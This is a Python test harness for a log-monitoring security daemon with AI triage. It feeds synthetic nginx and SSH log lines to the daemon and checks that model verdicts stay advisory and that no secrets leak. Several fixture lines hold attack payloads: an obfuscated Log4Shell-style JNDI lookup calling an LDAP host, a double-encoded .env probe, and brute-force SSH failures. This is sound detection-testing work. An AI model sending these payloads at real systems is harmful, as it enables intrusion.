#!/usr/bin/env python3
"""Explicit live first-run + SynapCores/OpenAI daemon acceptance.

This harness uses a paid provider account ONLY when explicitly invoked with its
private key file. It sends bounded synthetic TEST-NET evidence, not real login
attempts. Host lockdown/firewalls are never applied. Model mistakes remain
failures in the report; model-reported confidence is not measured accuracy.

Example (root agent runs this only after reviewing/building the implementation):
  python3 scripts/validate-ai-setup.py --engine-bin /verified/synapcores \\
      --api-key-file ~/.openai --bin-dir target/debug \\
      --state-dir local-demo/ai-frontier --leave-running

Without --state-dir, artifacts remain in a new private directory under
validation-results/. Without --leave-running, every owned daemon/backend is
stopped. Never pass the key value as a command argument.
"""
import argparse
import datetime
import hashlib
import ipaddress
import json
import os
from pathlib import Path
import re
import socket
import ssl
import stat
import struct
import subprocess
import time
import tomllib
import urllib.error
import urllib.parse
import urllib.request
import uuid

ROOT = Path(__file__).resolve().parents[1]
MAX_REPLY = 8 * 1024 * 1024
MARKER = "sentinel-never-retain-submitted-password-" + uuid.uuid4().hex
MAX_FIXTURE_PROVIDER_CALLS = 16
HOST_PATHS = ["/etc/ssh/sshd_config", "/etc/ssh/sshd_config.d/00-sentineld.conf", "/etc/sysctl.d/60-sentineld.conf", "/proc/sys/net/ipv4/conf/all/accept_redirects", "/proc/sys/net/ipv4/conf/all/send_redirects", "/proc/sys/net/ipv4/tcp_syncookies"]


def host_snapshot():
    result = {}
    for name in HOST_PATHS:
        try:
            path = Path(name)
            metadata = path.stat()
            result[name] = [hashlib.sha256(path.read_bytes()).hexdigest(), metadata.st_mode & 0o777, metadata.st_uid]
        except FileNotFoundError:
            result[name] = None
        except PermissionError:
            result[name] = "unavailable"
    return result


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, request, fp, code, message, headers, new_url):
        return None


def private_dir(path):
    if not path.exists():
        path.mkdir(parents=True, mode=0o700)
    metadata = path.lstat()
    if not stat.S_ISDIR(metadata.st_mode) or metadata.st_uid != os.geteuid() or metadata.st_mode & 0o077:
        raise RuntimeError("harness directory must be private and belong to the effective user")


def private_write(path, data):
    private_dir(path.parent)
    if not isinstance(data, bytes):
        data = data.encode()
    descriptor = os.open(path, os.O_WRONLY | os.O_CREAT | getattr(os, "O_NOFOLLOW", 0), 0o600)
    try:
        metadata = os.fstat(descriptor)
        if not stat.S_ISREG(metadata.st_mode) or metadata.st_uid != os.geteuid() or metadata.st_nlink != 1 or metadata.st_mode & 0o077:
            raise RuntimeError("unsafe harness output file")
        os.ftruncate(descriptor, 0)
        with os.fdopen(descriptor, "wb", closefd=False) as output:
            output.write(data)
            output.flush()
            os.fsync(descriptor)
    finally:
        os.close(descriptor)


def private_secret(path):
    descriptor = os.open(path, os.O_RDONLY | getattr(os, "O_NOFOLLOW", 0))
    try:
        metadata = os.fstat(descriptor)
        if not stat.S_ISREG(metadata.st_mode) or metadata.st_uid != os.geteuid() or metadata.st_nlink != 1 or metadata.st_mode & 0o077 or metadata.st_size > 8192:
            raise RuntimeError("credential file is not private, owned, bounded and regular")
        raw = os.read(descriptor, 8193).decode().strip()
        if len(raw) < 16 or any(character.isspace() for character in raw):
            raise RuntimeError("credential file must contain one raw token")
        return raw
    finally:
        os.close(descriptor)


def scalar(value):
    if isinstance(value, bool):
        return "true" if value else "false"
    if isinstance(value, str):
        return json.dumps(value, ensure_ascii=True)
    if isinstance(value, (int, float)):
        return repr(value)
    if isinstance(value, list) and all(not isinstance(item, dict) for item in value):
        return "[" + ", ".join(scalar(item) for item in value) + "]"
    raise TypeError("unsupported TOML value type")


def toml_document(document):
    """Emit the limited scalar/table/array-of-tables shapes in Config."""
    lines = []

    def table(value, prefix=(), header=None):
        if header:
            lines.extend(["", header])
        for name, item in value.items():
            if not isinstance(item, dict) and not (isinstance(item, list) and item and isinstance(item[0], dict)):
                lines.append(name + " = " + scalar(item))
        for name, item in value.items():
            path = prefix + (name,)
            dotted = ".".join(path)
            if isinstance(item, dict):
                table(item, path, "[" + dotted + "]")
            elif isinstance(item, list) and item and isinstance(item[0], dict):
                for child in item:
                    table(child, path, "[[" + dotted + "]]")

    table(document)
    return "\n".join(lines) + "\n"


def opener(ca_file=None):
    handlers = [urllib.request.ProxyHandler({}), NoRedirect()]
    if ca_file:
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        context.load_verify_locations(cafile=str(ca_file))
        handlers.append(urllib.request.HTTPSHandler(context=context))
    return urllib.request.build_opener(*handlers)


def request(client, url, body=None, token=None, timeout=5, as_json=True):
    headers = {}
    if body is not None:
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = "Bearer " + token
    value = urllib.request.Request(url, data=None if body is None else json.dumps(body).encode(), headers=headers)
    with client.open(value, timeout=timeout) as response:
        payload = response.read(MAX_REPLY + 1)
    if len(payload) > MAX_REPLY:
        raise RuntimeError("HTTP response exceeds harness bound")
    return json.loads(payload) if as_json else payload.decode()


def local_origin(value, secure=False):
    parsed = urllib.parse.urlsplit(value)
    expected = "https" if secure else "http"
    if parsed.scheme != expected or parsed.username or parsed.password or parsed.query or parsed.fragment or parsed.path not in ("", "/") or not parsed.port:
        raise RuntimeError("unexpected managed origin")
    if not ipaddress.ip_address(parsed.hostname).is_loopback:
        raise RuntimeError("harness refuses non-loopback service access")
    return value.rstrip("/")


def wait_until(check, process=None, seconds=60):
    deadline = time.monotonic() + seconds
    last = None
    while time.monotonic() < deadline:
        if process is not None and process.poll() is not None:
            raise RuntimeError("owned daemon exited; inspect its private log")
        try:
            result = check()
            if result:
                return result
        except (OSError, ValueError, KeyError, urllib.error.URLError) as error:
            last = type(error).__name__
        time.sleep(0.15)
    raise RuntimeError("condition exceeded its deadline" + (": " + last if last else ""))


def port_closed(origin):
    parsed = urllib.parse.urlsplit(origin)
    try:
        with socket.create_connection((parsed.hostname, parsed.port), timeout=0.3):
            return False
    except OSError:
        return True


def process_gone(pid):
    if not pid:
        return False
    try:
        os.kill(int(pid), 0)
        return False
    except ProcessLookupError:
        return True


def stop(process):
    if process is not None and process.poll() is None:
        process.terminate()
        try:
            process.wait(timeout=25)
        except subprocess.TimeoutExpired:
            process.kill()
            process.wait(timeout=5)
            raise RuntimeError("daemon required SIGKILL; owned-backend shutdown is not established")


def nginx(source, path="/", status=200, agent="Mozilla/5.0"):
    stamp = datetime.datetime.now(datetime.timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{source} - - [{stamp}] "GET {path} HTTP/1.1" {status} 12 "-" "{agent}"\n'


def ssh(source, count=1):
    return "".join(f"sshd[4242]: Failed password for operator from {source} port {41000 + index} ssh2\n" for index in range(count))


def read_audit(state):
    path = state / "audit.jsonl"
    if not path.exists():
        return []
    if path.stat().st_size > 16 * 1024 * 1024:
        raise RuntimeError("test audit unexpectedly exceeds 16 MiB")
    raw = path.read_bytes()
    # A concurrent append may leave an incomplete final line; committed lines
    # are what this observer can safely inspect before final verification.
    return [json.loads(line) for line in raw.split(b"\n")[:-1] if line]


def exact_json_value(left, right):
    """Preserve numeric types and float bits, including adjacent ULPs/-0.0."""
    if type(left) is not type(right):
        return False
    if isinstance(left, dict):
        return left.keys() == right.keys() and all(exact_json_value(left[key], right[key]) for key in left)
    if isinstance(left, list):
        return len(left) == len(right) and all(exact_json_value(a, b) for a, b in zip(left, right))
    if isinstance(left, float):
        return struct.pack("!d", left) == struct.pack("!d", right)
    return left == right


def replication_fidelity(local_entries, database_rows):
    """Compare every stored record without changing/deduplicating either side.

    Diagnostics deliberately contain only record IDs and field names. Journal
    bytes and model payloads are never repaired, normalized or rewritten.
    """
    fields = ("id", "seq", "ts_ms", "previous_hash", "hash", "payload")
    if len(local_entries) > 1000 or len(database_rows) > 1000:
        raise RuntimeError("replication comparison exceeds its 1000-record bound")
    local = {}
    duplicate_local = []
    for entry in local_entries:
        identifier = entry.get("id")
        if identifier in local:
            duplicate_local.append(identifier)
        else:
            local[identifier] = entry
    seen = set()
    duplicates = []
    unexpected = []
    mismatches = []
    for row in database_rows:
        if isinstance(row, list) and len(row) == len(fields):
            row = dict(zip(fields, row))
        if not isinstance(row, dict) or any(field not in row for field in fields):
            mismatches.append({"record_id": None, "fields": ["row_schema"]})
            continue
        identifier = row["id"]
        if not isinstance(identifier, str) or not re.fullmatch(r"[0-9a-f]{64}", identifier):
            mismatches.append({"record_id": None, "fields": ["id_format"]})
            continue
        if identifier in seen:
            duplicates.append(identifier)
        seen.add(identifier)
        original = local.get(identifier)
        if original is None:
            unexpected.append(identifier)
            continue
        wrong = [field for field in fields[:-1] if not exact_json_value(row[field], original.get(field))]
        try:
            payload = json.loads(row["payload"]) if isinstance(row["payload"], str) else None
        except (ValueError, TypeError):
            payload = None
        if not isinstance(row["payload"], str) or not exact_json_value(payload, original.get("payload")):
            wrong.append("payload")
        if wrong:
            mismatches.append({"record_id": identifier, "fields": wrong})
    missing = sorted(set(local) - seen)
    return {"matched": not (duplicate_local or duplicates or unexpected or mismatches or missing), "local_records": len(local_entries), "stored_rows": len(database_rows), "duplicate_local_ids": duplicate_local, "duplicate_stored_ids": duplicates, "unexpected_stored_ids": unexpected, "missing_stored_ids": missing, "mismatches": mismatches, "comparison": "Exact JSON value types and binary64 float bits plus ID, sequence, timestamp and chain hashes; no input rewriting."}


class Harness:
    def __init__(self, args):
        self.args = args
        self.state = args.state_dir.resolve() if args.state_dir else (ROOT / "validation-results" / ("ai-setup-" + uuid.uuid4().hex[:12]))
        private_dir(self.state)
        self.output = (args.output or self.state / "ai-setup-validation.json").resolve()
        self.started = time.monotonic()
        self.host_before = host_snapshot()
        self.process = None
        self.log_handle = None
        self.client = opener()
        self.dashboard = None
        self.backend_origin = None
        self.backend_pid = None
        self.backend_token_path = self.state / "managed-synapcores/synapcores.token"
        self.ca_path = self.state / "managed-synapcores/backend-ca.pem"
        self.report = {"passed": False, "integration_passed": False, "started_at_utc": datetime.datetime.now(datetime.timezone.utc).isoformat(), "scope": "Actual no-config first-run, authenticated pinned-TLS SynapCores, paid OpenAI triage and read-only dashboard; synthetic TEST-NET evidence; no host lockdown/firewall change.", "state_dir": str(self.state), "checks": [], "results": [], "provider_calls_limit": MAX_FIXTURE_PROVIDER_CALLS, "classification_limit": "Small synthetic functional fixture, not a production accuracy guarantee. Model confidence is not calibrated accuracy."}
        self.save()

    def save(self):
        self.report["elapsed_seconds"] = round(time.monotonic() - self.started, 3)
        private_write(self.output, json.dumps(self.report, indent=2) + "\n")

    def check(self, name, condition, detail=None, quality=False):
        item = {"name": name, "status": "passed" if condition else "failed", "kind": "classification" if quality else "integration"}
        if detail is not None:
            item["detail"] = detail
        self.report["checks"].append(item)
        self.save()
        print(f'[{item["status"]}] {name}', flush=True)
        return condition

    def launch(self, phase, extra=()):
        self.log_handle = (self.state / (phase + ".log")).open("ab")
        os.chmod(self.log_handle.name, 0o600)
        environment = {key: value for key, value in os.environ.items() if not key.startswith(("SENTINEL_", "AIDB_")) and key not in ("OPENAI_API_KEY", "ANTHROPIC_API_KEY")}
        command = [str(self.args.bin_dir.resolve() / "sentineld"), "--state-dir", str(self.state), "--no-prompt", *extra]
        self.process = subprocess.Popen(command, cwd=ROOT, env=environment, stdin=subprocess.DEVNULL, stdout=self.log_handle, stderr=subprocess.STDOUT, start_new_session=True)

    def snapshot(self):
        return request(self.client, self.dashboard + "/api/report")

    def ready(self):
        config_path = self.state / "config.toml"
        profile = wait_until(lambda: tomllib.loads(config_path.read_text()) if config_path.is_file() else None, self.process, 90)
        self.dashboard = local_origin("http://" + profile["metrics_bind"])
        snapshot = wait_until(lambda: self.snapshot(), self.process, 90)
        if snapshot.get("components", {}).get("managed_backend", {}).get("status") != "ready":
            snapshot = wait_until(lambda: (lambda value: value if value.get("components", {}).get("managed_backend", {}).get("status") == "ready" else None)(self.snapshot()), self.process, 20)
        self.backend_origin = local_origin(snapshot["components"]["managed_backend"]["endpoint"], secure=True)
        self.backend_pid = snapshot["components"]["managed_backend"].get("process_id")
        return profile, snapshot

    def stop_owned(self, name):
        endpoint = self.backend_origin
        backend_pid = self.backend_pid
        stop(self.process)
        self.process = None
        if self.log_handle:
            self.log_handle.close()
            self.log_handle = None
        if endpoint:
            closed = wait_until(lambda: port_closed(endpoint) and process_gone(backend_pid), seconds=10)
            self.check(name, bool(closed))

    def query(self, sql, parameters=()):
        token = private_secret(self.backend_token_path)
        client = opener(self.ca_path)
        response = request(client, self.backend_origin + "/v1/query/execute", {"sql": sql, "parameters": list(parameters), "max_rows": 1000}, token=token, timeout=15)
        if response.get("success") is False or response.get("error") or response.get("truncated") or not isinstance(response.get("data"), dict) or response["data"].get("truncated"):
            raise RuntimeError("SynapCores rejected bounded validation SQL")
        return response["data"]

    def calls(self):
        path = self.state / "provider/budget.json"
        if not path.exists():
            return 0
        data = json.loads(path.read_text())
        return int(data.get("calls", 0))

    def optout(self):
        directory = self.state / "optout"
        private_dir(directory)
        fixture = directory / "nginx.log"
        private_write(fixture, nginx("198.51.100.199", "/", 404, "nuclei"))
        token_path = directory / "storage.token"
        private_write(token_path, "synthetic-storage-token-not-a-real-credential")
        reservations = [socket.socket(), socket.socket()]
        for listener in reservations:
            listener.bind(("127.0.0.1", 0))
        port, unavailable_port = [listener.getsockname()[1] for listener in reservations]
        reservations[1].listen(1)
        profile = {"mode": "dry-run", "state_dir": str(directory), "metrics_bind": f"127.0.0.1:{port}", "intel": {"enabled": False}, "discovery": {"enabled": False}, "triage": {"enabled": False}, "synapcores": {"url": f"http://127.0.0.1:{unavailable_port}", "token_file": str(token_path), "timeout_secs": 1}, "sensors": [{"kind": "file_tail", "path": str(fixture), "parser": "nginx", "from_start": True}]}
        config = directory / "config.toml"
        private_write(config, toml_document(profile))
        command = [str(self.args.bin_dir.resolve() / "sentineld"), "--config", str(config), "--no-prompt", "--without-ai", "--synapcores-url", profile["synapcores"]["url"], "--token-file", str(token_path), "--triage-model", "unused-frontier-model"]
        log = (directory / "daemon.log").open("ab")
        os.chmod(log.name, 0o600)
        process = None
        try:
            reservations[0].close()
            process = subprocess.Popen(command, cwd=ROOT, stdin=subprocess.DEVNULL, stdout=log, stderr=subprocess.STDOUT)
            snapshot = wait_until(lambda: request(self.client, f"http://127.0.0.1:{port}/api/report"), process, 20)
            snapshot = wait_until(lambda: (lambda value: value if value.get("events", 0) >= 1 else None)(request(self.client, f"http://127.0.0.1:{port}/api/report")), process, 10)
            time.sleep(1.2)
            snapshot = request(self.client, f"http://127.0.0.1:{port}/api/report")
            ai = snapshot.get("ai", {})
            self.check("without-ai overrides manual backend and model flags", ai.get("enabled") is False and ai.get("model_calls", 0) == 0 and ai.get("completed_verdicts", 0) == 0)
        finally:
            stop(process)
            log.close()
            for listener in reservations:
                listener.close()

    def exercise(self):
        config_path = self.state / "config.toml"
        if config_path.exists():
            raise RuntimeError("choose a fresh state directory; refusing to overwrite an existing profile")
        self.optout()
        self.launch("first-run", ["--ai-key-file", str(self.args.api_key_file.resolve()), "--synapcores-bin", str(self.args.engine_bin.resolve())])
        profile, initial = self.ready()
        managed = initial["components"]["managed_backend"]
        self.check("first run generated private enabled AI profile", config_path.stat().st_mode & 0o077 == 0 and profile["managed_backend"]["enabled"] and profile["triage"]["enabled"] and profile["triage"]["auto_block"] is False)
        self.check("managed SynapCores authenticated with pinned HTTPS", managed.get("authenticated") is True and managed.get("pinned_tls") is True and self.ca_path.is_file() and self.backend_token_path.is_file())
        self.check("first-run environment scan and review plan exist", (self.state / "environment.json").is_file() and (self.state / "lockdown-plan.json").is_file() and profile["mode"] == "dry-run")
        first_token_hash = hashlib.sha256(private_secret(self.backend_token_path).encode()).hexdigest()
        first_ca_hash = hashlib.sha256(self.ca_path.read_bytes()).hexdigest()
        self.report["provider"] = profile["managed_backend"]["provider"]
        self.report["model"] = profile["managed_backend"]["model"]
        self.stop_owned("first-run stop also stopped the owned backend")

        # All second-phase sensor evidence comes from controlled fixture files.
        profile = tomllib.loads(config_path.read_text())
        profile["intel"]["enabled"] = False
        profile["discovery"]["auto_sensors"] = False
        profile["discovery"]["prompt_lockdown"] = False
        profile["triage"].update({"enabled": True, "auto_block": False, "review_blocked": True, "benign_sample_every": 1, "max_attempts": 1})
        profile["reporting"].update({"enabled": True, "max_recent": 256, "export_interval_secs": 5})
        profile["allowlist"] = list(dict.fromkeys(profile.get("allowlist", []) + ["192.0.2.0/24"]))
        nginx_file, ssh_file = self.state / "synthetic-nginx.log", self.state / "synthetic-ssh.log"
        private_write(nginx_file, "")
        private_write(ssh_file, "")
        profile["sensors"] = [{"kind": "file_tail", "path": str(nginx_file), "parser": "nginx", "from_start": True}, {"kind": "file_tail", "path": str(ssh_file), "parser": "ssh", "from_start": True}]
        private_write(config_path, toml_document(profile))
        self.launch("traffic-run")
        profile, restarted = self.ready()
        self.check("backend restart preserved durable key and TLS identity", first_token_hash == hashlib.sha256(private_secret(self.backend_token_path).encode()).hexdigest() and first_ca_hash == hashlib.sha256(self.ca_path.read_bytes()).hexdigest())
        self.check("controlled traffic phase disabled public feeds and automatic sensor selection", profile["intel"]["enabled"] is False and profile["discovery"]["auto_sensors"] is False and len(profile["sensors"]) == 2)
        initial_calls = self.calls()
        self.report["provider_calls_before_fixtures"] = initial_calls
        cases = [
            ("ordinary successful request", "198.51.100.21", "benign", nginx_file, nginx("198.51.100.21", "/health?password=" + MARKER, 200), 1),
            ("single missing favicon", "198.51.100.22", "benign", nginx_file, nginx("198.51.100.22", "/favicon.ico?token=" + MARKER, 404), 1),
            ("isolated SSH authentication failure", "198.51.100.23", "benign", ssh_file, ssh("198.51.100.23"), 1),
            ("double-encoded environment-file probe", "198.51.100.24", "attack", nginx_file, nginx("198.51.100.24", "/%252eenv?password=" + MARKER, 404), 1),
            ("scanner user agent", "198.51.100.25", "ambiguous", nginx_file, nginx("198.51.100.25", "/", 404, "nuclei/3.3"), 1),
            ("obfuscated JNDI query", "198.51.100.26", "attack", nginx_file, nginx("198.51.100.26", "/search?q=${${::-j}${::-n}${::-d}${::-i}:ldap://example.invalid/x}&password=" + MARKER, 404), 1),
            ("five SSH authentication failures", "198.51.100.27", "attack", ssh_file, ssh("198.51.100.27", 5), 2),
        ]
        baseline_events = restarted.get("events", 0)
        for label, source, expected, path, lines, minimum_results in cases:
            if self.calls() - initial_calls >= MAX_FIXTURE_PROVIDER_CALLS:
                self.check("fixture request budget allowed remaining scenarios", False, "stopped adding fixtures at the configured request bound")
                break
            with path.open("ab") as output:
                output.write(lines.encode())
                output.flush()
                os.fsync(output.fileno())
            def complete():
                value = self.snapshot()
                matches = [item for item in value.get("ai", {}).get("recent", []) if item.get("source") == source and item.get("status") not in ("queued", "pending", "running")]
                return (value, matches) if len(matches) >= minimum_results else None
            try:
                current, results = wait_until(complete, self.process, 150)
            except RuntimeError as error:
                self.check(label + " received typed model results", False, str(error))
                self.report["results"].append({"label": label, "source": source, "expected": expected, "results": [], "error": "no durable model result before deadline"})
                continue
            clean_results = [{key: item.get(key) for key in ("incident_id", "provider", "model", "method", "status", "verdict", "category", "confidence", "rationale", "proposed_action", "committed_action")} for item in results]
            self.report["results"].append({"label": label, "source": source, "expected": expected, "results": clean_results})
            self.check(label + " received typed model results", len(results) >= minimum_results and all(item.get("verdict") in ("benign", "suspicious", "malicious") and item.get("provider") == self.report["provider"] and item.get("model") == self.report["model"] and bool(item.get("rationale")) for item in results))
            classes = [item.get("verdict") for item in results]
            if expected == "benign":
                self.check(label + " was not classified malicious", bool(classes) and all(value in ("benign", "suspicious") for value in classes), {"observed": classes}, quality=True)
            elif expected == "attack":
                # A five-failure campaign has both an early sampled observation
                # and the later strong finding; qualify the strong finding only.
                strong_ids = {record["payload"].get("incident_id") for record in read_audit(self.state) if record.get("payload", {}).get("type") == "triage" and record["payload"].get("event", {}).get("src") == source and record["payload"].get("finding", {}).get("score", 0) >= 100}
                strong = [item for item in results if item.get("incident_id") in strong_ids]
                self.check(label + " strong finding was not classified benign", bool(strong) and all(item.get("verdict") in ("suspicious", "malicious") for item in strong), {"observed": [item.get("verdict") for item in strong]}, quality=True)
            self.save()

        # Protected observations exercise real detector/policy while remaining
        # ineligible for AI admission and any block action.
        with nginx_file.open("ab") as output:
            output.write((nginx("127.0.0.1", "/.env", 404) + nginx("192.0.2.7", "/.env", 404)).encode())
            output.flush()
            os.fsync(output.fileno())
        final = wait_until(lambda: (lambda value: value if value.get("events", 0) >= baseline_events + 13 else None)(self.snapshot()), self.process, 20)
        html = request(self.client, self.dashboard + "/report", as_json=False)
        records = read_audit(self.state)
        triage_records = [entry["payload"] for entry in records if entry.get("payload", {}).get("type") == "triage"]
        benign_reviews = [entry for entry in triage_records if entry.get("finding", {}).get("score") == 0 and isinstance(entry.get("verdict"), dict)]
        strong_reviews = [entry for entry in triage_records if entry.get("finding", {}).get("score", 0) >= 100 and isinstance(entry.get("verdict"), dict)]
        self.check("AI reviewed both zero-score benign samples and strong deterministic detections", bool(benign_reviews) and bool(strong_reviews))
        self.check("dashboard exposes real provider model verdicts and explanations", final.get("ai", {}).get("completed_verdicts", 0) >= 8 and self.report["model"] in html and self.report["provider"] in html and "model-reported" in html and any(item.get("rationale") for item in final.get("ai", {}).get("recent", [])))
        protected = [entry["payload"] for entry in records if entry.get("payload", {}).get("type") == "event" and entry["payload"].get("event", {}).get("src") in ("127.0.0.1", "192.0.2.7")]
        self.check("protected sources never blocked or submitted to AI", len(protected) >= 2 and all(entry.get("decision", {}).get("action") not in ("block", "would_block", "rate_limit") for entry in protected) and not any(entry.get("event", {}).get("src") in ("127.0.0.1", "192.0.2.7") for entry in triage_records))
        self.check("model recommendations remained advisory", profile["triage"]["auto_block"] is False and all(entry.get("decision", {}).get("action") in ("notify", "ignore") for entry in triage_records) and final.get("enforcement", {}).get("applied", 0) == 0)
        def stored_counts():
            def count(sql, parameters=()):
                row = self.query(sql, parameters)["rows"][0]
                return int(row.get("n", 0) if isinstance(row, dict) else row[0])
            counts = {"all": count("SELECT COUNT(*) AS n FROM sentinel_records"), "triage": count("SELECT COUNT(*) AS n FROM sentinel_records WHERE payload LIKE $1", ['%"type":"triage"%'])}
            return counts if counts["triage"] >= len(triage_records) else None
        stored = wait_until(stored_counts, self.process, 30)
        self.check("SynapCores contains actual daemon evidence and AI verdict records", stored["all"] >= 20 and stored["triage"] >= len(triage_records) and bool(triage_records), {"stored_records": stored["all"], "stored_triage_records": stored["triage"], "local_triage_records": len(triage_records)})
        fidelity = None
        deadline = time.monotonic() + 30
        while time.monotonic() < deadline:
            unchanged_local = read_audit(self.state)
            rows = self.query("SELECT id,seq,ts_ms,previous_hash,hash,payload FROM sentinel_records ORDER BY seq").get("rows")
            if not isinstance(rows, list):
                raise RuntimeError("replication SQL returned no bounded rows array")
            fidelity = replication_fidelity(unchanged_local, rows)
            if fidelity["matched"] or fidelity["mismatches"] or fidelity["duplicate_stored_ids"] or fidelity["duplicate_local_ids"] or fidelity["unexpected_stored_ids"]:
                break
            time.sleep(0.2)
        self.check("every replicated payload and hash-chain field exactly matches the untouched local journal", bool(fidelity and fidelity["matched"]), fidelity)
        runtime = final.get("components", {}).get("runtime", {})
        self.check("audit reported no evidence loss", runtime.get("sentinel_audit_dropped_total", 0) == 0 and runtime.get("sentinel_audit_errors_total", 0) == 0)
        ctl = self.args.bin_dir.resolve() / "sentinelctl"
        verified = subprocess.run([str(ctl), "verify-audit", str(self.state / "audit.jsonl")], capture_output=True, text=True, timeout=10)
        self.check("independent CLI verified the retained audit hash chain", verified.returncode == 0)
        self.check("observable host lockdown settings were unchanged", self.host_before == host_snapshot())
        private_write(self.state / "observed-dashboard.json", json.dumps(final, indent=2) + "\n")
        private_write(self.state / "observed-dashboard.html", html)
        known_secrets = [private_secret(self.args.api_key_file), private_secret(self.backend_token_path)]
        known_secrets += [private_secret(self.state / "managed-synapcores" / name) for name in ("admin-password", "jwt-secret", "encryption-key")]
        retained = [self.state / name for name in ("audit.jsonl", "config.toml", "observed-dashboard.json", "observed-dashboard.html", "first-run.log", "traffic-run.log", "managed-synapcores/backend.log")]
        retained.extend(self.state.joinpath("reports").glob("activity.*"))
        texts = [path.read_text(errors="replace") for path in retained if path.is_file()]
        texts.append(json.dumps(self.report))
        self.check("retained evidence and logs excluded submitted and provider credentials", all(MARKER not in text and all(secret not in text for secret in known_secrets) and not re.search(r"aidb_[A-Za-z0-9_-]{24,}", text) for text in texts))
        calls = self.calls() - initial_calls
        self.report["provider_requests_for_fixtures"] = calls
        self.check("real provider calls stayed within the explicit fixture bound", calls <= MAX_FIXTURE_PROVIDER_CALLS, {"actual": calls, "maximum": MAX_FIXTURE_PROVIDER_CALLS})
        self.report["receipt"] = {"daemon_pid": self.process.pid, "backend_pid": self.backend_pid, "dashboard_url": self.dashboard + "/report", "report_json_url": self.dashboard + "/api/report", "backend_url": self.backend_origin, "backend_ca_file": str(self.ca_path), "backend_token_file": str(self.backend_token_path), "config": str(config_path), "state_dir": str(self.state)}
        self.save()

    def finish(self):
        failed = [item for item in self.report["checks"] if item["status"] == "failed"]
        mechanical = [item for item in failed if item["kind"] == "integration"]
        self.report["integration_passed"] = not mechanical
        self.report["passed"] = not failed
        keep = self.args.leave_running and not mechanical and self.process is not None and self.process.poll() is None
        if not keep:
            try:
                self.stop_owned("final cleanup stopped the owned backend")
            except (OSError, RuntimeError) as error:
                self.check("final cleanup stopped owned processes", False, str(error))
                self.report["integration_passed"] = False
                self.report["passed"] = False
        elif self.log_handle:
            self.log_handle.close()
            self.log_handle = None
        self.report["kept_running"] = bool(keep)
        self.report["finished_at_utc"] = datetime.datetime.now(datetime.timezone.utc).isoformat()
        self.save()
        print("Report: " + str(self.output), flush=True)
        if keep:
            print("Dashboard: " + self.dashboard + "/report", flush=True)
        return 0 if self.report["passed"] else 1


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--engine-bin", type=Path, required=True)
    parser.add_argument("--api-key-file", type=Path, required=True)
    parser.add_argument("--bin-dir", type=Path, default=ROOT / "target/debug")
    parser.add_argument("--state-dir", type=Path)
    parser.add_argument("--leave-running", action="store_true", help="keep this test daemon for a subsequent explicit benchmark/demo; requires --state-dir")
    parser.add_argument("--output", type=Path)
    args = parser.parse_args()
    if args.leave_running and not args.state_dir:
        parser.error("--leave-running requires an explicit persistent --state-dir")
    if not args.engine_bin.is_file() or not all((args.bin_dir / name).is_file() for name in ("sentineld", "sentinelctl")):
        parser.error("qualified engine and built sentineld/sentinelctl binaries are required")
    private_secret(args.api_key_file)
    harness = Harness(args)
    try:
        harness.exercise()
    except (Exception, KeyboardInterrupt) as error:
        harness.check("harness completed every stage", False, type(error).__name__ + ": " + str(error))
    return harness.finish()


if __name__ == "__main__":
    raise SystemExit(main())
